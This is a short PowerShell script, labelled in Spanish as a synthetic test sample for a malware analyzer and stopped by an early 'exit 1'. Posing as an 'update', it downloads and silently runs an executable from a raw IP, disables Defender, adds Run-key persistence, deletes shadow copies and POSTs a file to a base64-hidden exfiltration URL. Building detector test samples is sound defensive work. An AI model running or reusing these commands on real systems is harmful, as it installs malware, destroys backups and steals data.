# MUESTRA SINTÉTICA PARA PROBAR EL ANALIZADOR DE CENTINELA. NO EJECUTAR.
# La primera instrucción termina el script para que no haga nada si alguien lo abre con PowerShell.
exit 1

# Script de "actualización"
$u = 'http://91.92.248.10/payload.exe'
$p = "$env:APPDATA\svc.exe"
Set-MpPreference -DisableRealtimeMonitoring $true
(New-Object Net.WebClient).DownloadFile($u, $p)
Start-Process $p -WindowStyle Hidden
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'Updater' -Value $p
vssadmin delete shadows /all /quiet
$b = [System.Convert]::FromBase64String('aHR0cDovL2V4ZmlsLmV4YW1wbGUudG9wL3VwbG9hZA==')
Invoke-WebRequest -Uri ([Text.Encoding]::UTF8.GetString($b)) -Method POST -InFile C:\Users\Public\datos.zip
